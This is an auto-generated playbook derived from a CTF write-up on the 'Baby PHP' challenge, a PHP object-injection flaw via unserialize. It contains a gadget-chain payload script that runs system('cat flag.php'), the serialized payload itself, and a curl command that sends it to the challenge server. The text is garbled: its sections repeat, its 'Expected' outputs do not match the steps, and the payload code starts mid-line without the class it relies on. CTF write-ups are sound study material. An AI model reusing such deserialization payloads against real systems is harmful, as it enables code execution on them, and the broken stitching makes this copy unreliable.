# Baby PHP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4697C6DA2E09B027`
> Repository: siunam321/CTF-Writeups
> Original path: HKUST-Firebird-CTF-Competition-2025/Web/Baby-PHP/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKUST-Firebird-CTF-Competition-2025/Web/Baby-PHP/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** HKUST Firebird CTF Competition 2025
**Difficulty:** 

## Description

Solved by: @siunam 4 solves / 894 points Author: @ppcc Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 4 solves / 894 points Author: @ppcc Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Baby PHP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

curl, file

## Phases

### enumeration: Enumeration

Index page: In here, we are given the PHP source code of this page. After a quick look, we need to provide a GET parameter called payload, otherwise it'll call PHP function highlight_file to show the source code of this PHP script: If we have provided the payload parameter, it'll deserialize it via PHP function unserialize (The deserialization errors are suppressed via the @ error control operator): With that said, this PHP script basically allows us to perform PHP object injection, or commonly

```php
class A
{
    public $class;
    
    public function __destruct() 
    {
        $this->class->func();
    }
}
```

**Expected:** [...]
if (!isset($_GET['payload'])) {
    highlight_file(__FILE__);
    exit;
}
...
[...]
$payload = $_GET['payload'];

$a = @unserialize($payload);

exit;
...
class E {
    [...]
    public function __call($method, $args) {
        if ($this->i === $this->j and $this->i !== $this->j) {
            echo file_get_contents( __DIR__ . "/flag.php" );
        }
    }
}

### enumeration: Enumeration (command 2)

Index page: In here, we are given the PHP source code of this page. After a quick look, we need to provide a GET parameter called payload, otherwise it'll call PHP function highlight_file to show the source code of this PHP script: If we have provided the payload parameter, it'll deserialize it via PHP function unserialize (The deserialization errors are suppressed via the @ error control operator): With that said, this PHP script basically allows us to perform PHP object injection, or commonly

```php
class E {
    public $i;
    public $j;

    public function __call($method, $args) {
        if ($this->i === $this->j and $this->i !== $this->j) {
            echo file_get_contents( __DIR__ . "/flag.php" );
        }
    }
}
```

**Expected:** [...]
if (!isset($_GET['payload'])) {
    highlight_file(__FILE__);
    exit;
}
...
[...]
$payload = $_GET['payload'];

$a = @unserialize($payload);

exit;
...
class E {
    [...]
    public function __call($method, $args) {
        if ($this->i === $this->j and $this->i !== $this->j) {
            echo file_get_contents( __DIR__ . "/flag.php" );
        }
    }
}

### enumeration: Enumeration (command 3)

Index page: In here, we are given the PHP source code of this page. After a quick look, we need to provide a GET parameter called payload, otherwise it'll call PHP function highlight_file to show the source code of this PHP script: If we have provided the payload parameter, it'll deserialize it via PHP function unserialize (The deserialization errors are suppressed via the @ error control operator): With that said, this PHP script basically allows us to perform PHP object injection, or commonly

```php
class D {
    public $msgA;
    public $msgB;
    public $msgC;

    public function __call($method, $args) 
    {
        // Same message same hash
        if (FALSE == $condition1 = ($this->msgA == $this->msgB and hash('md5', $this->msgA) == hash('md5', $this->msgB))) {
            return;
        }

        // Different message same hash
        if (FALSE == $condition2 = ($this->msgB !== $this->msgC and hash('md5', $this->msgB) == hash('md5', $this->msgC))) {
            return;
        }

        // Same message different hash
        if (FALSE == $condition3 = ($this->msgC == $this->msgA and hash('md5', $this->msgC) !== hash('md5', $this->msgA))) {
            return;
        }

        // Additional check if all the conditions are met
        $final_condition = $condition1 and $condition2 and $condition3 and $this->msgA === $this->msgB and $this->msgB === $this->msgC and
            hash('md5', $this->msgA) === hash('md5', $this->msgB) and hash('md5', $this->msgB) === hash('md5', $this->msgC);

        if ($final_condition) {
            echo file_get_contents( __DIR__ . "/flag.php" );
        }
    }
}
```

**Expected:** [...]
if (!isset($_GET['payload'])) {
    highlight_file(__FILE__);
    exit;
}
...
[...]
$payload = $_GET['payload'];

$a = @unserialize($payload);

exit;
...
class E {
    [...]
    public function __call($method, $args) {
        if ($this->i === $this->j and $this->i !== $this->j) {
            echo file_get_contents( __DIR__ . "/flag.php" );
        }
    }
}

### exploitation: Exploitation

Armed with above information, we can craft the following serialized object string to gain RCE! payload.php Flag: <REDACTED_FLAG>

```php
class = new B();
$a->class->command = "system('cat flag.php');";
$a->class->guess = 1; // this could be any integer value
$a->class->random_number = &$a->class->guess; // bypass the for loop check

$serialized = serialize($a);
echo $serialized;
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Baby-PHP)-[2025.01.13|17:31:31(HKT)]
└> php payload.php
O:1:"A":1:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}}
[...]

### exploitation: Exploitation (command 2)

Armed with above information, we can craft the following serialized object string to gain RCE! payload.php Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Baby-PHP)-[2025.01.13|17:33:41(HKT)]
└> curl --get http://phoenix-chal.firebird.sh:36010/ --data-urlencode "payload=O:1:\"A\":1:{s:5:\"class\";O:1:\"B\":3:{s:7:\"command\";s:23:\"system('cat flag.php');\";s:5:\"guess\";i:1;s:13:\"random_number\";R:4;}}"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Baby-PHP)-[2025.01.13|17:31:31(HKT)]
└> php payload.php
O:1:"A":1:{s:5:"class";O:1:"B":3:{s:7:"command";s:23:"system('cat flag.php');";s:5:"guess";i:1;s:13:"random_number";R:4;}}
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HKUST-Firebird-CTF-Competition-2025/Web/Baby-PHP/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKUST-Firebird-CTF-Competition-2025/Web/Baby-PHP/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
